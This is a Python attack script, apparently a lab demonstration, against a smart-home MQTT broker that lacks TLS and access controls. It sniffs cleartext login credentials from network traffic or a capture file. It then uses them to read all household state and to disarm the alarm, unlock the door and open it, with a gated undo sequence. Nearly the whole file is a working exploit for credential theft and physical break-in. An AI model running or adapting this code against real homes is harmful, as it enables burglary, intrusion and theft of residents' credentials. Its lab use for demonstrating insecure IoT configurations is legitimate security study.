#!/usr/bin/env python3
"""open_broker_takeover.py — LAB USE ONLY. No-TLS + no-ACL house takeover.

Demonstrates, against the config_no_tls scenario (plaintext 1883, password auth,
NO ACLs), that a same-LAN attacker can own the whole house in two steps:

  1. SNIFF. With no TLS, every MQTT CONNECT crosses the wire in cleartext. A
     passive capture on tcp/1883 yields a real username + password (any device
     or user account will do — see parse_connect()).
  2. TAKEOVER. With no ACLs, ANY authenticated client may publish/subscribe to
     every topic. Connecting with the sniffed creds, the attacker reads all
     household state (smarthome/#) and then: DISARM the alarm, UNLOCK and OPEN
     the door. Order matters — opening a *locked* door trips the alarm
     (firmware/esp32-clients/src/devices/door.cpp), so disarm first.

Attacker model: on the LAN, no TLS, no prior credentials, not the broker admin,
no firmware/physical access. To actually see a victim's CONNECT you must be
positioned to observe the traffic (run on the Pi, a mirror/SPAN port, or an
ARP-spoofed MITM). That positioning is NOT performed by this script.

Credentials are never written to disk (sniffed creds stay in memory; provided
creds come from flags/env/prompt).

Safety: reading is the default and is harmless. Actuation (--takeover /
--restore) is gated behind --arm. --restore is the undo: CLOSE -> LOCK -> ARM
-> LED OFF.

Usage:
  # read-only: sniff creds live, then dump household state
  sudo python3 open_broker_takeover.py --iface en0

  # full break-in (gated): disarm, unlock, open
  sudo python3 open_broker_takeover.py --iface en0 --takeover --arm

  # undo
  python3 open_broker_takeover.py --user owner --takeover --restore --arm
  # (--user reads the password from $MQTT_TAKEOVER_PASSWORD or prompts)

  # parse creds from a capture instead of sniffing live (no root needed)
  python3 open_broker_takeover.py --pcap mqtt.pcap --takeover --arm
"""
from __future__ import annotations

import argparse
import getpass
import os
import struct
import sys
import threading
import time
from datetime import datetime
from typing import Dict, List, Optional, Tuple

Creds = Tuple[Optional[str], Optional[str]]  # (username, password)

# ── TARGET / ACTIONS ──────────────────────────────────────────────────────
BROKER_IP: str = "192.168.0.16"
PORT: int = 1883                         # plaintext — no TLS in this scenario
STATE_WILDCARD: str = "smarthome/#"      # no ACL -> we may read everything

# (topic, payload) command steps. Disarm BEFORE opening a locked door.
TAKEOVER_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/alarm/actions", "DISARM"),
    ("smarthome/door/lock", "UNLOCK"),
    ("smarthome/door/position", "OPEN"),
]
# Undo. LOCK is rejected while the door is open, so CLOSE first.
RESTORE_SEQUENCE: List[Tuple[str, str]] = [
    ("smarthome/door/position", "CLOSED"),
    ("smarthome/door/lock", "LOCK"),
    ("smarthome/alarm/actions", "ARM"),
    ("smarthome/led/actions", "OFF"),
]

QOS: int = 1
CONNECT_TIMEOUT: int = 10
PUB_TIMEOUT: int = 5


# ══ MQTT CONNECT credential parser (pure stdlib; unit-tested) ══════════════
def _read_field(buf: bytes, i: int) -> Tuple[bytes, int]:
    """Read a 2-byte length-prefixed field; return (data, next_index)."""
    (length,) = struct.unpack_from("!H", buf, i)
    start = i + 2
    end = start + length
    if end > len(buf):
        raise ValueError("length-prefixed field runs past end of buffer")
    return buf[start:end], end


def _decode_remaining_length(buf: bytes, i: int) -> Tuple[int, int]:
    """Decode the MQTT variable-length 'Remaining Length'; return (value, next_index)."""
    multiplier = 1
    value = 0
    while True:
        b = buf[i]
        i += 1
        value += (b & 0x7F) * multiplier
        if (b & 0x80) == 0:
            return value, i
        multiplier *= 128
        if multiplier > 128 ** 3:
            raise ValueError("malformed Remaining Length")


def parse_connect(payload: bytes) -> Optional[Creds]:
    """Extract (username, password) from a raw MQTT 3.1/3.1.1 CONNECT packet.

    Returns None if `payload` is not a CONNECT packet or is malformed. Either
    element of the tuple may be None if that field is absent. Strings are
    UTF-8 decoded (errors replaced) which is fine for the lab's ASCII creds.
    """
    try:
        if len(payload) < 2 or (payload[0] >> 4) != 1:  # 1 == CONNECT
            return None
        _, i = _decode_remaining_length(payload, 1)
        _protocol, i = _read_field(payload, i)          # "MQTT" / "MQIsdp"
        _level = payload[i]
        flags = payload[i + 1]
        i += 2
        i += 2                                           # keep-alive
        _client_id, i = _read_field(payload, i)          # payload: client id
        if flags & 0x04:                                 # will flag
            _, i = _read_field(payload, i)               # will topic
            _, i = _read_field(payload, i)               # will message
        username = password = None
        if flags & 0x80:                                 # username flag
            raw, i = _read_field(payload, i)
            username = raw.decode("utf-8", "replace")
        if flags & 0x40:                                 # password flag
            raw, i = _read_field(payload, i)
            password = raw.decode("utf-8", "replace")
        return username, password
    except (IndexError, ValueError, struct.error):
        return None


# ══ PHASE 1 — SNIFF (passive, read-only) ═══════════════════════════════════
def _creds_from_packet(pkt) -> Optional[Creds]:
    from scapy.packet import Raw
    if not pkt.haslayer(Raw):
        return None
    creds = parse_connect(bytes(pkt[Raw].load))
    if creds and creds[0]:          # only CONNECTs that actually carry a username
        return creds
    return None


def sniff_live(iface: Optional[str], count: int, timeout: int) -> Dict[str, Optional[str]]:
    """Live-capture MQTT CONNECTs on tcp/<PORT> and return {username: password}."""
    from scapy.all import sniff

    found: Dict[str, Optional[str]] = {}

    def cb(pkt) -> None:
        creds = _creds_from_packet(pkt)
        if creds and creds[0] not in found:
            found[creds[0]] = creds[1]
            print(f"[sniff] captured cleartext CONNECT creds -> {creds[0]!r}:{creds[1]!r}",
                  file=sys.stderr, flush=True)

    print(f"[sniff] listening on {iface or 'default iface'} for CONNECTs to tcp/{PORT} "
          f"(up to {count}, {timeout}s)...", file=sys.stderr, flush=True)
    sniff(iface=iface, filter=f"tcp port {PORT}", prn=cb, store=False,
          timeout=timeout, stop_filter=lambda _p: len(found) >= count)
    return found


def sniff_pcap(path: str) -> Dict[str, Optional[str]]:
    """Parse MQTT CONNECT creds from a saved capture; return {username: password}."""
    from scapy.all import rdpcap

    found: Dict[str, Optional[str]] = {}
    for pkt in rdpcap(path):
        creds = _creds_from_packet(pkt)
        if creds:
            found.setdefault(creds[0], creds[1])  # type: ignore[arg-type]
            print(f"[pcap] found cleartext CONNECT creds -> {creds[0]!r}:{creds[1]!r}",
                  file=sys.stderr, flush=True)
    return found


# ══ PHASE 2 — TAKEOVER (connect plaintext, read, actuate) ══════════════════
def _teardown(c) -> None:
    if c is None:
        return
    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass


def connect_plaintext(user: str, password: Optional[str]):
    """Connect to the broker over PLAINTEXT with sniffed/given creds (no TLS)."""
    import paho.mqtt.client as mqtt

    state: Dict[str, object] = {"rc": None}
    ev = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["rc"] = reason_code
        ev.set()

    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="",
                    clean_session=True, reconnect_on_failure=False)
    c.username_pw_set(user, password)
    c.on_connect = on_connect
    try:
        c.connect(BROKER_IP, PORT, keepalive=60)   # NOTE: no tls_set() -> cleartext
    except Exception as e:
        print(f"[takeover] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return None
    c.loop_start()
    if not ev.wait(CONNECT_TIMEOUT):
        print(f"[takeover] no CONNACK within {CONNECT_TIMEOUT}s", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    rc = state["rc"]
    if rc.is_failure:  # type: ignore[union-attr]
        print(f"[takeover] authentication REFUSED: {rc}", file=sys.stderr, flush=True)
        _teardown(c)
        return None
    print(f"[takeover] authenticated to {BROKER_IP}:{PORT} as {user!r} ({rc}).",
          file=sys.stderr, flush=True)
    return c


def dump_state(client, timeout: int) -> None:
    """Subscribe smarthome/# and print retained + live state ('get my info')."""
    def on_message(client, userdata, msg):
        ts = datetime.now().strftime("%H:%M:%S")
        payload = msg.payload.decode("utf-8", "replace")
        print(f"  {ts}  {msg.topic}: {payload!r} (retain={int(msg.retain)})",
              file=sys.stderr, flush=True)

    client.on_message = on_message
    client.subscribe(STATE_WILDCARD, qos=QOS)
    print(f"[read] subscribed {STATE_WILDCARD}; listening {timeout}s for state "
          f"(no ACL = we see everything)...", file=sys.stderr, flush=True)
    time.sleep(timeout)


def run_sequence(client, sequence: List[Tuple[str, str]], label: str) -> None:
    for topic, payload in sequence:
        info = client.publish(topic, payload=payload, qos=QOS, retain=False)
        try:
            info.wait_for_publish(timeout=PUB_TIMEOUT)
            ok = info.is_published()
        except Exception:
            ok = False
        print(f"[{label}] {topic} <- {payload!r} {'sent' if ok else 'NOT confirmed'}",
              file=sys.stderr, flush=True)


# ══ MAIN ════════════════════════════════════════════════════════════════════
def obtain_creds(args: argparse.Namespace) -> Optional[Creds]:
    if args.user:
        pw = args.password or os.environ.get("MQTT_TAKEOVER_PASSWORD") \
            or getpass.getpass(f"MQTT password for {args.user!r}: ")
        return args.user, pw
    found = sniff_pcap(args.pcap) if args.pcap \
        else sniff_live(args.iface, args.count, args.sniff_timeout)
    if not found:
        return None
    user = next(iter(found))
    return user, found[user]


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="no-TLS + no-ACL house takeover (sniff creds, then control the house)")
    src = p.add_argument_group("credential source (default: live sniff)")
    src.add_argument("--iface", help="interface for live sniff (default: scapy's default)")
    src.add_argument("--count", type=int, default=1, help="stop after N distinct creds (default 1)")
    src.add_argument("--sniff-timeout", type=int, default=120,
                     help="live sniff timeout in seconds (default 120)")
    src.add_argument("--pcap", help="parse creds from a .pcap instead of sniffing live")
    src.add_argument("--user", help="skip sniffing; use this username")
    src.add_argument("--password", help="password for --user (else $MQTT_TAKEOVER_PASSWORD / prompt)")

    act = p.add_argument_group("actions")
    act.add_argument("--read-timeout", type=int, default=5,
                     help="seconds to listen on smarthome/# (default 5)")
    act.add_argument("--takeover", action="store_true",
                     help="actuate the break-in: DISARM -> UNLOCK -> OPEN (needs --arm)")
    act.add_argument("--restore", action="store_true",
                     help="undo: CLOSE -> LOCK -> ARM -> LED OFF (needs --arm)")
    act.add_argument("--arm", action="store_true",
                     help="safety gate required to actuate (--takeover/--restore)")
    return p.parse_args()


def main() -> int:
    args = parse_args()

    print("=" * 68, file=sys.stderr, flush=True)
    print(" no-TLS + no-ACL house takeover — LAB USE ONLY", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP}:{PORT} (plaintext)", file=sys.stderr, flush=True)
    print("=" * 68, file=sys.stderr, flush=True)

    actuating = args.takeover or args.restore
    if actuating and not args.arm:
        print("[refused] --takeover/--restore actuate real devices (unlock the door, "
              "disarm the alarm). Re-run with --arm; undo with --restore --arm.",
              file=sys.stderr, flush=True)
        return 2

    creds = obtain_creds(args)
    if creds is None or not creds[0]:
        print("[ABORT] no credentials captured. Ensure a device/user CONNECTs while "
              "sniffing, that you can see the traffic (mirror/ARP-spoof/on-Pi), and "
              "that the broker is the no-TLS scenario on tcp/%d." % PORT,
              file=sys.stderr, flush=True)
        return 1

    user, password = creds
    client = connect_plaintext(user, password)
    if client is None:
        return 1

    try:
        dump_state(client, args.read_timeout)
        if args.restore:
            print("[restore] undoing: CLOSE -> LOCK -> ARM -> LED OFF.",
                  file=sys.stderr, flush=True)
            run_sequence(client, RESTORE_SEQUENCE, "restore")
        if args.takeover:
            print("[WARNING] actuating break-in now: DISARM -> UNLOCK -> OPEN. "
                  "Undo with --restore --arm.", file=sys.stderr, flush=True)
            run_sequence(client, TAKEOVER_SEQUENCE, "takeover")
        if not actuating:
            print("[read-only] done. Add --takeover --arm to actuate, or --restore --arm "
                  "to undo.", file=sys.stderr, flush=True)
    finally:
        _teardown(client)
    return 0


if __name__ == "__main__":
    sys.exit(main())
